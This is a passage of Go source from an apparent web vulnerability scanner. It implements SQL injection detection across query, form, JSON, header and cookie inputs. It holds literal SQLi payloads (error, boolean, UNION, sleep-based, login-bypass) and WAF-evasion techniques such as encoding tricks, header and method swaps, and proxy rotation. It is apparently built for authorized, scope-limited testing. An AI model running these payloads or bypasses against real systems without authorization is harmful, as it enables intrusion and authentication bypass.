// SQLi deep runner (plan/89 v2): each injectable point gets its OWN
// environment — GET query, POST form, POST JSON, HEADER, COOKIE —
// with six confirmation methods, not just the generic probe's error
// signatures. (1) Error-based: a DB error signature appears in the
// probe and not the baseline (the generic test, kept here so the
// deep runner is the only SQLi test); the error signature also
// fingerprints the DBMS, which picks the time and extraction
// payloads. (2) Boolean-based: a TRUE condition returns the normal
// page and a FALSE condition returns a different page — plus the
// arithmetic-differential pair (5*5=25 vs 5*5=24). (3) UNION-based:
// ORDER BY finds the column count, then UNION SELECT returns a
// fixed marker in the body. (4) Time-based: a TRUE/FALSE sleep
// pair (SLEEP(5) vs SLEEP(0)) per DBMS — never a single slow
// response. (5) Extraction (MySQL only): extractvalue returns the
// fixed marker in the error text. (6) Login-bypass (auth-hinted
// POST forms only): confirmed by a session/redirect change, never
// a bare 200. One candidate per point per method. Own budget
// SQLIDeepCap=600. No DROP/DELETE/UPDATE/INSERT, no stacked
// queries, read-only SELECT-family only.
package pack

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/url"
	"strings"
	"time"

	"shikari/core"
	"shikari/core/gate"
	"shikari/core/sessions"
	"shikari/core/waf"
	"shikari/discovery"
	a05inj "shikari/modules/a05_injection"
)

// SQLIDeepCap is the deep SQLi runner's own probe budget.
// 1200: a clean point costs ~23 probes (error 3 + boolean 8 +
// UNION scan 10 + time 2) and a header point ~13; the twin's
// ~35 input points + ~30 header points need ~1200. The cap is
// a safety bound, not a target — clean points are fast (no
// sleeps), only the time pairs wait.
const SQLIDeepCap = 1200

// SQLIDeepStats is what the deep SQLi run reports.
type SQLIDeepStats struct {
	Points       int    `json:"points"`
	Probes       int    `json:"probes"`
	Capped       bool   `json:"capped"`
	POSTPoints   int    `json:"post_points"`
	HeaderPoints int    `json:"header_points"`
	CookiePoints int    `json:"cookie_points"`
	ErrorHits    int    `json:"error_hits"`
	BoolHits     int    `json:"bool_hits"`
	UnionHits    int    `json:"union_hits"`
	TimeHits     int    `json:"time_hits"`
	ExtractHits  int    `json:"extract_hits"`
	BypassHits   int    `json:"bypass_hits"`
	DBMS         string `json:"dbms"`
	// WAF bypass (Resilience Phase B): attempts the Session
	// consumed, attempts whose response stopped being
	// blocked, attempts still blocked, and JS-challenge
	// responses seen (0 retries for those).
	WAFAttempts   int `json:"waf_attempts"`
	WAFWorked     int `json:"waf_worked"`
	WAFBlocked    int `json:"waf_blocked"`
	WAFChallenges int `json:"waf_challenges"`
}

// sqliDeepPoint is one injectable point.
type sqliDeepPoint struct {
	target  string
	param   string
	kind    string // "query" | "post-form" | "post-json" | "header" | "cookie"
	action  string
	page    string
	header  string   // kind=header only: the header name
	cookies string   // kind=cookie only: the full session Cookie header to preserve
	cookie  string   // kind=cookie only: the session's current value for this cookie
	fields  []string // post-form only: all form fields (login-bypass sends the full form)
}

// sqliHeaderNames are the headers the deep runner tests (GSA
// #297478: SQLi via User-Agent).
var sqliHeaderNames = []string{"User-Agent", "Referer", "X-Forwarded-For"}

// sqliBenignHeader returns the benign baseline value for a tested
// header: a standard browser UA, the target's own origin as the
// referer, localhost as the forwarded-for.
func sqliBenignHeader(name, target string) string {
	switch name {
	case "User-Agent":
		return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
	case "Referer":
		if u, err := url.Parse(target); err == nil && u.Host != "" {
			return u.Scheme + "://" + u.Host + "/"
		}
		return "https://localhost/"
	case "X-Forwarded-For":
		return "127.0.0.1"
	}
	return BaselineMarker
}

// CollectSQLIDeepPoints gathers injectable points from the
// inventory: GET query params, POST form fields, POST JSON fields,
// plus header points (3 per endpoint) and cookie points (one per
// session cookie name, per endpoint; skipped with a note when
// there is no session cookie).
func CollectSQLIDeepPoints(inv discovery.Inventory, sessionCookie string) ([]sqliDeepPoint, []string) {
	var out []sqliDeepPoint
	var skips []string
	for _, ep := range huntSurfaceEndpoints(inv, "sqli-deep") {
		for _, p := range ep.Params {
			out = append(out, sqliDeepPoint{target: stripQuery(ep.URL), param: p, kind: "query", page: ep.URL})
		}
		for _, f := range ep.Forms {
			if strings.ToUpper(f.Method) != "POST" {
				continue
			}
			action := resolveRef(ep.URL, f.Action)
			for _, in := range f.Inputs {
				out = append(out, sqliDeepPoint{target: stripQuery(action), param: in, kind: "post-form", action: stripQuery(action), page: ep.URL, fields: f.Inputs})
			}
		}
		for _, jf := range ep.JSONFields {
			out = append(out, sqliDeepPoint{target: stripQuery(ep.URL), param: jf, kind: "post-json", action: stripQuery(ep.URL), page: ep.URL})
		}
		// Header points: the same three headers on every endpoint
		// that processes input (params, forms or JSON fields).
		// A header is only interesting where the app does
		// something with input — a static asset's User-Agent is
		// never SQL. (GSA #297478: the UA was logged by the app.)
		if len(ep.Params) > 0 || len(ep.Forms) > 0 || len(ep.JSONFields) > 0 {
			for _, h := range sqliHeaderNames {
				out = append(out, sqliDeepPoint{target: stripQuery(ep.URL), param: "header:" + h, kind: "header", page: ep.URL, header: h})
			}
		}
	}
	// Cookie points: one per session cookie name, on every
	// endpoint. The session cookie is the source of the names
	// (plan/89 design: no Set-Cookie capture exists anywhere —
	// katana emits no cookies and core has no cookie jar).
	if sessionCookie == "" {
		skips = append(skips, "sqli-deep: no session cookie — cookie points skipped")
		return out, skips
	}
	cookies, err := sessions.ParseHeaderCookies(sessionCookie)
	if err != nil || len(cookies) == 0 {
		skips = append(skips, "sqli-deep: session cookie unparsable — cookie points skipped")
		return out, skips
	}
	if len(cookies) > 5 {
		skips = append(skips, fmt.Sprintf("sqli-deep: %d session cookies — testing the first 5 only", len(cookies)))
		cookies = cookies[:5]
	}
	for _, ep := range huntSurfaceEndpointsMode(inv, "sqli-deep-cookies", false) {
		for _, ck := range cookies {
			out = append(out, sqliDeepPoint{target: stripQuery(ep.URL), param: "cookie:" + ck.Name, kind: "cookie", page: ep.URL, cookies: sessionCookie, cookie: ck.Value})
		}
	}
	return out, skips
}

// withCookieValue returns the Cookie header with one named cookie
// set to value, preserving the rest of the session.
func withCookieValue(header, name, value string) string {
	parts := strings.Split(header, ";")
	for i, p := range parts {
		p = strings.TrimSpace(p)
		if strings.HasPrefix(p, name+"=") {
			parts[i] = name + "=" + value
			return strings.Join(parts, "; ")
		}
	}
	if len(parts) == 1 && strings.TrimSpace(parts[0]) == "" {
		return name + "=" + value
	}
	return header + "; " + name + "=" + value
}

// sqliFingerprint maps a DB error signature to its DBMS (the
// signature list is a05inj.SQLiErrorSignatures). "generic" means
// the error fired but the DBMS is unknown.
func sqliFingerprint(sig string) string {
	switch {
	case strings.Contains(sig, "mysql"), strings.Contains(sig, "you have an error in your sql syntax"):
		return "mysql"
	case strings.Contains(sig, "unclosed quotation mark"), strings.Contains(sig, "microsoft ole db"), strings.Contains(sig, "sqlserver"):
		return "mssql"
	case strings.HasPrefix(sig, "ora-"):
		return "oracle"
	case strings.Contains(sig, "postgresql"), strings.Contains(sig, "pg_query"):
		return "postgres"
	case strings.Contains(sig, "sqlite"):
		return "sqlite"
	}
	return "generic"
}

// sqliSleepPair returns the (sleep, control) payloads for a DBMS:
// SLEEP(5) vs SLEEP(0). SQLite has no sleep function (skipped),
// Oracle's sleep needs a procedure call (skipped for now).
func sqliSleepPair(dbms string) (sleep, control string, ok bool) {
	switch dbms {
	case "mysql", "generic":
		return "' AND SLEEP(5)-- ", "' AND SLEEP(0)-- ", true
	case "postgres":
		return "' AND pg_sleep(5)-- ", "' AND pg_sleep(0)-- ", true
	case "mssql":
		return "' WAITFOR DELAY '0:0:5'-- ", "' WAITFOR DELAY '0:0:0'-- ", true
	}
	return "", "", false
}

// sqliDeepSend sends one value to one point and returns the
// response + how long it took. GET query points go through the
// probe URL; POST form points send a form-encoded body; POST JSON
// points send a JSON body; header points set one header on a GET;
// cookie points send the session cookie with one cookie's value
// replaced (the rest of the session is preserved).
func sqliDeepSend(c *core.Client, scope *core.Scope, pt sqliDeepPoint, value string, approved bool) (*core.Result, time.Duration) {
	t0 := time.Now()
	var res *core.Result
	var err error
	// NEXT141: SessionCookie thread — pt.cookies non-cookie
	// point par own-session cookie hai (chain hop auth-wall).
	cookieHdr := map[string]string{}
	if pt.cookies != "" && pt.kind != "cookie" {
		cookieHdr["Cookie"] = pt.cookies
	}
	switch pt.kind {
	case "post-form":
		body := url.Values{}
		body.Set(pt.param, value)
		res, err = c.PostFormWithHeaders(pt.action, body, cookieHdr, approved)
	case "post-json":
		b, _ := json.Marshal(map[string]string{pt.param: value})
		res, err = c.PostJSONWithHeaders(pt.action, b, cookieHdr, approved)
	case "header":
		hdr := map[string]string{pt.header: value}
		for k, v := range cookieHdr {
			hdr[k] = v
		}
		_, res, err = fetchProbeHeaders(c, scope, pt.target, hdr)
	case "cookie":
		cookie := withCookieValue(pt.cookies, strings.TrimPrefix(pt.param, "cookie:"), value)
		res, err = c.DoWithCookie("GET", pt.target, approved, cookie)
	default:
		if pt.cookies != "" {
			_, res, err = fetchProbeHeaders(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value), cookieHdr)
		} else {
			_, res, err = fetchProbe(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value))
		}
	}
	if err != nil || res == nil {
		return nil, time.Since(t0)
	}
	return res, time.Since(t0)
}

// sqliDeepSendVariant sends one value to one point with a WAF
// bypass variant applied (Resilience Phase B). A zero Variant
// (ID "") is a plain send — identical to sqliDeepSend. The
// variant changes the DELIVERY only; the payload value is
// unchanged, except the encoding variants, which use the
// runner's own sqliEncode (the same two encodings the old
// error-method ladder used — no new encoding is invented
// here). The runner records the returned variant in the proof
// (bypass=<id>) so the reconfirm replays it.
func sqliDeepSendVariant(c *core.Client, scope *core.Scope, pt sqliDeepPoint, value string, v waf.Variant, approved bool) (*core.Result, time.Duration) {
	switch v.Family {
	case waf.FamilyEncoding:
		return sqliDeepSend(c, scope, pt, sqliEncode(value, v.ID), approved)
	case waf.FamilyHeader:
		return sqliDeepSendHeaders(c, scope, pt, value, wafBrowserUAHeaders(pt), approved)
	case waf.FamilyMethod:
		return sqliDeepSendMethod(c, scope, pt, value, v.ID, approved)
	case waf.FamilyTiming:
		return sqliDeepSend(c, scope, pt, value, approved)
	}
	return sqliDeepSend(c, scope, pt, value, approved)
}

// wafBrowserUAHeaders is the header variant's delivery: the
// runner's own benign browser UA (the same UA the baseline
// uses for a User-Agent point) plus a browser Accept-Language.
// When the tested header IS User-Agent, the payload is the UA,
// so the variant sets only Accept-Language there — the UA
// itself is never overwritten by the variant.
func wafBrowserUAHeaders(pt sqliDeepPoint) map[string]string {
	h := map[string]string{"Accept-Language": "en-US,en;q=0.9"}
	if pt.kind == "header" && pt.header == "User-Agent" {
		return h
	}
	h["User-Agent"] = sqliBenignHeader("User-Agent", pt.target)
	return h
}

// sqliDeepSendHeaders is sqliDeepSend with extra headers: the
// header variant's delivery. Query points GET with headers;
// POST points send the single-field body with headers; header
// points send the tested header plus the extras. Cookie points
// have no header variant (the cookie send API takes no
// headers) — the selector never returns one for them.
func sqliDeepSendHeaders(c *core.Client, scope *core.Scope, pt sqliDeepPoint, value string, headers map[string]string, approved bool) (*core.Result, time.Duration) {
	if pt.cookies != "" && pt.kind != "cookie" {
		merged := map[string]string{"Cookie": pt.cookies}
		for k, v := range headers {
			merged[k] = v
		}
		headers = merged
	}
	t0 := time.Now()
	var res *core.Result
	var err error
	switch pt.kind {
	case "post-form":
		body := url.Values{}
		body.Set(pt.param, value)
		res, err = c.PostFormWithHeaders(pt.action, body, headers, approved)
	case "post-json":
		b, _ := json.Marshal(map[string]string{pt.param: value})
		res, err = c.PostJSONWithHeaders(pt.action, b, headers, approved)
	case "header":
		merged := map[string]string{pt.header: value}
		for k, v := range headers {
			if _, taken := merged[k]; !taken {
				merged[k] = v
			}
		}
		_, res, err = fetchProbeHeaders(c, scope, pt.target, merged)
	default:
		_, res, err = fetchProbeHeaders(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value), headers)
	}
	if err != nil || res == nil {
		return nil, time.Since(t0)
	}
	return res, time.Since(t0)
}

// sqliDeepSendMethod is sqliDeepSend with the HTTP method
// swapped (the method variant's delivery): a query point's
// value goes as a POST form field, a POST point's value goes
// as a GET query param. Header/cookie points have no method
// variant — the selector never returns one for them.
func sqliDeepSendMethod(c *core.Client, scope *core.Scope, pt sqliDeepPoint, value, variantID string, approved bool) (*core.Result, time.Duration) {
	t0 := time.Now()
	var res *core.Result
	var err error
	switch variantID {
	case "post-method":
		body := url.Values{}
		body.Set(pt.param, value)
		res, err = c.PostForm(pt.target, body, approved)
	case "get-method":
		_, res, err = fetchProbe(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value))
	default:
		return sqliDeepSend(c, scope, pt, value, approved)
	}
	if err != nil || res == nil {
		return nil, time.Since(t0)
	}
	return res, time.Since(t0)
}

// sqliDeepSendForm sends a full POST form: every field gets the
// benign marker except the target field, which gets value. The
// login-bypass test needs the whole form (a real login rejects a
// single-field POST before it ever reaches the SQL).
func sqliDeepSendForm(c *core.Client, scope *core.Scope, pt sqliDeepPoint, value string, approved bool) (*core.Result, time.Duration) {
	t0 := time.Now()
	body := url.Values{}
	for _, f := range pt.fields {
		body.Set(f, BaselineMarker)
	}
	body.Set(pt.param, value)
	res, err := c.PostForm(pt.action, body, approved)
	if err != nil || res == nil {
		return nil, time.Since(t0)
	}
	return res, time.Since(t0)
}

// sqliDeepSendFormHeaders is sqliDeepSendForm with extra headers
// (Resilience Phase C C4a, §4.2 — the login-bypass header variant:
// the full form with a browser-like User-Agent, the Phase B
// PostFormWithHeaders pattern). The full form is still sent
// (siblings benign); only the delivery gains headers.
func sqliDeepSendFormHeaders(c *core.Client, scope *core.Scope, pt sqliDeepPoint, value string, headers map[string]string, approved bool) (*core.Result, time.Duration) {
	t0 := time.Now()
	body := url.Values{}
	for _, f := range pt.fields {
		body.Set(f, BaselineMarker)
	}
	body.Set(pt.param, value)
	res, err := c.PostFormWithHeaders(pt.action, body, headers, approved)
	if err != nil || res == nil {
		return nil, time.Since(t0)
	}
	return res, time.Since(t0)
}

// sqliDeepLoginSend sends one login-bypass value with a WAF
// bypass variant applied (Resilience Phase C C4a, §4.2). The
// delivery rules, per variant family:
//
//   - encoding: the encoding applies to the TARGET field only
//     (siblings stay benign — the full form is always sent);
//   - header: the full form with browser headers
//     (PostFormWithHeaders — the Phase B pattern);
//   - anything else (zero Variant = plain, timing = RetrySame,
//     and — defensively — a method variant, which the Session
//     never offers on login points): the plain full form. A
//     login POST is never re-sent as a GET — that would break
//     the login flow instead of bypassing anything.
func sqliDeepLoginSend(c *core.Client, scope *core.Scope, pt sqliDeepPoint, value string, v waf.Variant, approved bool) (*core.Result, time.Duration) {
	switch v.Family {
	case waf.FamilyEncoding:
		return sqliDeepSendForm(c, scope, pt, sqliEncode(value, v.ID), approved)
	case waf.FamilyHeader:
		return sqliDeepSendFormHeaders(c, scope, pt, value, wafBrowserUAHeaders(pt), approved)
	}
	return sqliDeepSendForm(c, scope, pt, value, approved)
}

// sqliHasLoginMarkers reports whether the first 4 KiB of a body
// still looks like a login page (Resilience Phase C C4a, §4.3):
// a "login" / "sign in" / "password" marker, case-insensitive.
// The design's literal rule — a dashboard that happens to carry
// one of these words reads as not-auth (a false negative, never
// a false authenticated verdict).
func sqliHasLoginMarkers(body string) bool {
	head := body
	if len(head) > 4096 {
		head = head[:4096]
	}
	low := strings.ToLower(head)
	return strings.Contains(low, "login") || strings.Contains(low, "sign in") || strings.Contains(low, "password")
}

// sqliDeepSessionCheck verifies a login-bypass signal with a
// session-establishment GET (Resilience Phase C C4a, DESIGN
// §4.3): after the login POST signals away/newCookie, and
// BEFORE the candidate is emitted, fetch the post-login landing
// page with the session cookie and check whether the session is
// really authenticated.
//
//   - targetURL: the POST's redirect Location, resolved against
//     pt.target (the away case); the login page itself when
//     there is no Location (the newCookie case — fetch the same
//     page again). An out-of-scope target is refused by the
//     client's scope guard, which reads as inconclusive.
//   - cookie: the POST response's Set-Cookie name=value pairs,
//     joined with "; " (attributes dropped). The cookie VALUE
//     is never logged, stored, or proofed — it appears nowhere
//     in the returned detail.
//   - the GET is scope-guarded, rate-limited, and follows
//     redirects (it is a verification read, not a probe). On a
//     403 WITHOUT a WAF marker: ONE RetrySame — backoff + proxy
//     rotation, the same GET again. A WAF-blocked 403 gets no
//     retry (there is no payload to encode on a GET), and a 429
//     gets none either (the design retries 403 only).
//   - the GETs spend NO bypass budget: the retry rotates the
//     pool directly instead of going through Session.Next,
//     which would spend one shared-budget unit (§4.3 forbids
//     that). Max 2 GETs per login candidate (first + one
//     RetrySame).
//
// Verdicts: "authenticated" (200, no login markers in the first
// 4 KiB, AND the GET's final URL is not the login page — DESIGN
// §4.3 conjunct (c), C4 fixround), "inconclusive" (403/429/transport
// error/out-of-scope — the candidate is still emitted, severity
// unchanged, with the detail saying the session is UNCONFIRMED),
// "not-auth" (200 but the login form again — the candidate is
// REJECTED, the detail is empty and the caller writes the skip
// note). A Result with an empty FinalURL (built without a live
// request, e.g. a test fixture) falls back to the status + markers
// verdict only — an unknown final URL never rejects.
// sleep is the backoff sleep (the runner passes the WAF
// Session's Sleep; the reconfirm passes time.Sleep); nil means
// no sleep before the retry.
func sqliDeepSessionCheck(c *core.Client, pt sqliDeepPoint, res *core.Result, sleep func(time.Duration), targetType string) (string, string) {
	targetURL := ""
	if loc := res.Headers.Get("Location"); loc != "" {
		if u, err := url.Parse(loc); err == nil {
			if u.IsAbs() {
				targetURL = u.String()
			} else if base, err := url.Parse(pt.target); err == nil {
				targetURL = base.ResolveReference(u).String()
			}
		}
	}
	if targetURL == "" {
		targetURL = pt.page
	}
	var pairs []string
	for _, sc := range res.Headers.Values("Set-Cookie") {
		if nv := strings.SplitN(sc, ";", 2)[0]; strings.Contains(nv, "=") {
			pairs = append(pairs, strings.TrimSpace(nv))
		}
	}
	cookie := strings.Join(pairs, "; ")
	getRes, getErr := c.GetWithCookie(targetURL, cookie)
	if getRes != nil && getRes.Status == 403 && waf.Detect(getRes) != waf.SignalWAFBlock {
		if sleep != nil {
			sleep(waf.Backoff(0))
		}
		if c.Pool != nil {
			if targetType == "" {
				targetType = "unknown"
			}
			c.Pool.RotateFor(targetType)
		}
		getRes, getErr = c.GetWithCookie(targetURL, cookie)
	}
	if getRes == nil {
		if getErr != nil && strings.Contains(getErr.Error(), "scope guard") {
			return "inconclusive", "session GET inconclusive (out-of-scope redirect target) - session UNCONFIRMED, confirm manually before reporting"
		}
		return "inconclusive", "session GET inconclusive (transport error) - session UNCONFIRMED, confirm manually before reporting"
	}
	switch getRes.Status {
	case 200:
		if sqliHasLoginMarkers(getRes.Body) {
			return "not-auth", ""
		}
		// C4 fixround (DESIGN §4.3 conjunct (c)): a 200 with
		// no login markers is still not-auth when the GET ended
		// back on the login page — a JS-rendered login shell
		// (React/Vue mount point, no markers in its first 4
		// KiB) would otherwise read as authenticated, a false
		// confirmation. An empty FinalURL is unknown, never
		// the login page — the (a)+(b) verdict above stands.
		if sqliFinalURLIsLoginPage(getRes.FinalURL, pt.page) {
			return "not-auth", ""
		}
		return "authenticated", fmt.Sprintf("session GET %s -> 200, not login page", targetURL)
	default:
		return "inconclusive", fmt.Sprintf("session GET inconclusive (%d) - session UNCONFIRMED, confirm manually before reporting", getRes.Status)
	}
}

// sqliFinalURLIsLoginPage reports whether the session GET's final
// URL — after redirects — is still the login page (Resilience
// Phase C C4 fixround, DESIGN §4.3 conjunct (c)): the final URL's
// path contains "login" (case-insensitive), or the final URL equals
// the login page (pt.page) under normalization (lowercase
// scheme+host, trailing slash stripped). An empty final URL (a
// Result built without a live request) never counts as the login
// page — unknown is not a rejection.
func sqliFinalURLIsLoginPage(finalURL, loginPage string) bool {
	if finalURL == "" {
		return false
	}
	if u, err := url.Parse(finalURL); err == nil {
		if strings.Contains(strings.ToLower(u.Path), "login") {
			return true
		}
	}
	normFinal := sqliNormalizeLoginURL(finalURL)
	return normFinal != "" && normFinal == sqliNormalizeLoginURL(loginPage)
}

// sqliNormalizeLoginURL lowercases the scheme+host of a URL and
// strips a trailing slash from the path, so "HTTPS://Host/Login/"
// and "https://host/Login" compare equal. The query (if any) is
// kept as-is. An unparseable URL, or one without scheme+host,
// normalizes to "" (never equal to a real page).
func sqliNormalizeLoginURL(raw string) string {
	u, err := url.Parse(raw)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return ""
	}
	norm := strings.ToLower(u.Scheme) + "://" + strings.ToLower(u.Host) + strings.TrimSuffix(u.Path, "/")
	if u.RawQuery != "" {
		norm += "?" + u.RawQuery
	}
	return norm
}

// sqliBaselineValue is the benign value the baseline send uses for
// a point: the marker for query/form/JSON, the benign header value
// for header points, the session's own value for cookie points.
func sqliBaselineValue(pt sqliDeepPoint) string {
	switch pt.kind {
	case "header":
		return sqliBenignHeader(pt.header, pt.target)
	case "cookie":
		return pt.cookie
	}
	return BaselineMarker
}

// sqliEncode applies one bypass encoding to a payload value:
// double-URL-encode, or /**/ for spaces. Case variation is left
// to the payload text itself. The bypass ladder retries a
// 403-filtered probe with these, at most twice per method.
func sqliEncode(value, encoding string) string {
	switch encoding {
	case "double-encode":
		return url.QueryEscape(value)
	case "comment-spaces":
		return strings.ReplaceAll(value, " ", "/**/")
	}
	return value
}

// sqliProofVariant returns the proof token for a bypass variant
// (Resilience Phase B): "encoding=<id>" for encoding variants
// (the pre-Phase-B token, which the reconfirm already replays),
// "bypass=<id>" for header/method variants. A zero Variant —
// including the timing variant "retry-same", whose delivery is
// identical to plain — returns "" (nothing to replay).
func sqliProofVariant(v waf.Variant) string {
	switch v.Family {
	case waf.FamilyEncoding:
		return "encoding=" + v.ID
	case waf.FamilyHeader, waf.FamilyMethod:
		return "bypass=" + v.ID
	}
	return ""
}

// deepProofRef builds the proof ref for a deep-runner candidate
// whose payload is a HAND-BUILT value, not a sampled magic
// payload (R4, DESIGN.md §6.3.4 — the §1D.1 fix). It resolves the
// value through resolveMagicPayload (payload_probe.go:176): when
// the value IS a regenerated magic payload's Text, the proof keeps
// the "magic:<class>" prefix and the hash resolves — the generic
// reconfirm can load it. When it is not, the proof uses the
// "deep:<class>" prefix with the same direct sha256 of the value.
//
// Why the fallback exists, proven by fixture (R4 REPORT §6.7):
// every hand-built deep-runner value fails resolution — the SQLi
// error/boolean/UNION/time/login literals are not members of the
// regenerated "sqli" class (the MagicCap=512 cap cuts the
// generator off before the quote fragments are reached), the XSS
// per-context payloads fail because NO magic generator named
// "xss" exists at all (the classes are xss-reflected /
// xss-stored / xss-dom), and 7 of the 8 SSTI templates fail (the
// 7*8 blind template is not a generated base — numPairs has no
// (7,8) — and the ${}/erb/#{} templates are cut off by the same
// 512 cap). A proof that claimed "magic:" for one of those values
// asserted a loadable ref that does not exist, and the generic
// reconfirm rejected the candidate as "magic payload unloadable"
// — that is the defect that rejected the 12 SSTI candidates.
//
// The fallback loses nothing: the deep reconfirmers
// (ReconfirmSQLIDeep / ReconfirmXSSDeep) replay from the
// param/kind/scenario tokens and never load the hash, so the hash
// here is an identifier, not a loadable ref. What it gains is
// honesty — no consumer can mistake it for a magic ref again.
// The direct hash string is identical in both branches (a
// resolving value hashes to the same sha256 either way); only the
// prefix changes. resolveMagicPayload regenerates the class on
// every call (~512 small payloads); proof sites run once per
// candidate, next to network-bound probes, so no cache is kept.
func deepProofRef(class, value, param, kind, rest string) string {
	sum := sha256.Sum256([]byte(value))
	hash := hex.EncodeToString(sum[:])
	prefix := "deep:" + class
	if _, err := resolveMagicPayload(class, hash); err == nil {
		prefix = "magic:" + class
	}
	proof := prefix + " sha256:" + hash + " param=" + param + " kind=" + kind
	if rest != "" {
		proof += " " + rest
	}
	return proof
}

// sqliBodySimilar reports whether two responses look like the
// same page: same status and body length within 15%. It is a
// coarse check, used only for the boolean TRUE/FALSE contrast
// (a TRUE that matches the baseline and a FALSE that does not).
func sqliBodySimilar(a, b *core.Result) bool {
	if a == nil || b == nil {
		return false
	}
	if a.Status != b.Status {
		return false
	}
	la, lb := a.BodyLength, b.BodyLength
	if la == 0 && lb == 0 {
		return true
	}
	diff := la - lb
	if diff < 0 {
		diff = -diff
	}
	bigger := la
	if lb > bigger {
		bigger = lb
	}
	if bigger == 0 {
		return true
	}
	return float64(diff)/float64(bigger) <= 0.15
}

// RunSQLIDeep runs the deep SQLi test over the inventory's
// points. It returns candidates, stats, and skip notes. Methods
// run cheap-first and stop at the first confirmation per point:
// error (+ DBMS fingerprint + MySQL extraction) -> boolean
// (+ arithmetic pair) -> UNION (column count, then marker) ->
// time (TRUE/FALSE sleep pair per DBMS) -> login-bypass
// (auth-hinted POST forms only, full form sent).
// RunSQLIDeep runs the deep test at normal depth (Batch 6: the
// zero RunOptions). For aggressive depth use RunSQLIDeepOpts.
func RunSQLIDeep(c *core.Client, inv discovery.Inventory, scope *core.Scope, approved bool, sessionCookie string) ([]core.Candidate, SQLIDeepStats, []string) {
	return RunSQLIDeepOpts(c, inv, scope, approved, sessionCookie, core.RunOptions{})
}

// RunSQLIDeepOpts is RunSQLIDeep with a plumbed-through run-options
// value (cred-lane Batch 6): aggressive mode raises the
// runner's own probe budget via opts.DeepCap, it never
// changes scope, the confirmation gates, or the rate cap.
func RunSQLIDeepOpts(c *core.Client, inv discovery.Inventory, scope *core.Scope, approved bool, sessionCookie string, opts core.RunOptions) (out []core.Candidate, stats SQLIDeepStats, skips []string) {
	c = deepClient(c, opts) // watchdog ctx: timeout cancels in-flight probes (lane C)
	// Named returns: the WAF-stats defer below mutates stats
	// at return time, and a defer only reaches the caller
	// through a NAMED return (an unnamed `return out, stats,
	// skips` copies stats before the defer runs).
	deepCap := opts.DeepCap(SQLIDeepCap)
	// Lane C (23 Dec 2026 orphan): cancellation is respected
	// between probes, in send()/emit()/gate consults below,
	// and the in-flight request cancels via deepClient. A
	// cancelled run returns promptly with a named degraded
	// skip; candidates emitted BEFORE the cancel stay in the
	// sink, nothing is emitted after it (no late side
	// effects from a goroutine the watchdog already gave up
	// on). The defer guarantees the named skip on every
	// return path, exactly once.
	cancelNoted := false
	defer func() {
		if opts.Cancelled() && !cancelNoted {
			skips = append(skips, "sqli-deep: cancelled by watchdog (timeout/stall) - degraded: partial results kept, remaining points not probed, no late side effects")
		}
	}()

	points, cskips := CollectSQLIDeepPoints(inv, sessionCookie)
	if opts.SessionCookie != "" {
		for i := range points {
			if points[i].kind != "cookie" {
				points[i].cookies = opts.SessionCookie
			}
		}
	}
	skips = append(skips, cskips...)
	stats.Points = len(points)
	for _, p := range points {
		switch p.kind {
		case "post-form", "post-json":
			stats.POSTPoints++
		case "header":
			stats.HeaderPoints++
		case "cookie":
			stats.CookiePoints++
		}
	}
	if len(points) == 0 {
		skips = append(skips, "sqli-deep: no injectable points in the inventory")
		return out, stats, skips
	}

	// WAF session (Resilience Phase B): the bypass budget is
	// per-hunt, so one session serves the whole runner. The
	// audit dir is the run's session dir (opts.WAFAuditDir,
	// empty for library callers — then no strategy.json row
	// is written); the run ID is its base name. The recorder
	// is the run's store (nil for library callers). The pool
	// is the client's proxy pool (nil when no proxies are
	// configured — rotation is then a no-op).
	wafSess := waf.NewSession(waf.SessionConfig{
		Tool: "sqli-deep", Target: scope.Target, TargetType: opts.WAFTargetType,
		RunID: wafRunID(opts.WAFAuditDir), AuditDir: opts.WAFAuditDir,
		Recorder: opts.WAFRecorder, Pool: c.Pool, MaxPerHunt: opts.WAFMaxPerHunt,
		Budget: opts.WAFBudget,
	})
	defer func() {
		stats.WAFAttempts = wafSess.Attempts()
		stats.WAFWorked = wafSess.Worked()
		stats.WAFBlocked = wafSess.Blocked()
		stats.WAFChallenges = wafSess.Challenges()
	}()

	// Error payloads: the same safe set the generic probe used
	// (a single quote and a classic error trigger). The deep
	// runner keeps the error test so it is the only SQLi test.
	errorPayloads := []string{"'", "\"", "' OR '1'='1"}
	// Boolean payloads: TRUE and FALSE pairs. The value is the
	// whole param value (a numeric or quoted context is tried
	// by the two forms). The arithmetic pair mirrors GSA
	// #297478: the response must follow the arithmetic
	// (5*5=25 true, 5*5=24 false).
	boolPairs := [][2]string{
		{"1 AND 1=1", "1 AND 1=2"},
		{"' AND '1'='1", "' AND '1'='2"},
		{"1 AND 5*5=25", "1 AND 5*5=24"},
		{"' AND 5*5=25-- ", "' AND 5*5=24-- "},
	}
	// UNION marker: a fixed string the UNION SELECT returns in
	// the body. Marker-only — never user tables, never real data.
	unionMarker := "SHIKARI_UNION_7x9"

	sent := 0
	baseFail := 0
	send := func() bool {
		if opts.Cancelled() {
			return false
		}
		if sent >= deepCap {
			stats.Capped = true
			return false
		}
		sent++
		stats.Probes++
		return true
	}
	n := 0
	// emit appends a candidate to the run's results and, when the
	// caller attached a sink (opts.OnDeepCandidate), hands it over
	// the moment it is found (defect (f), 2026-12-03): the runner
	// only returned candidates in memory, so a 10m watchdog
	// timeout discarded everything it had found — r8 proved it
	// (0 points / 0 probes / 0 candidates, 0 inj_sqli lines in
	// candidates-partial.jsonl). The hunt's sink appends each
	// candidate to candidates-partial.jsonl, and the hunt merges
	// that file back on timeout. A nil sink changes nothing.
	// NEXT140(a) cell emission: ek cell per owned point,
	// nosql exemplar shape. Completeness guard point ke
	// aakhir me: applicable method adhoora = degraded
	// incomplete, partial coverage proven-clean kabhi nahi.
	cells := newCellTrack(opts, "sqli-deep", "sqli", &sent)
	refs := make([]cellRef, len(points))
	for i, p := range points {
		refs[i] = cellRef{p.target, p.param, p.kind}
	}
	emit := func(cd core.Candidate) {
		if opts.Cancelled() {
			// Late side-effect guard: the watchdog already
			// returned; writing to the sink now would race
			// the hunt's merge. Dropped, and the degraded
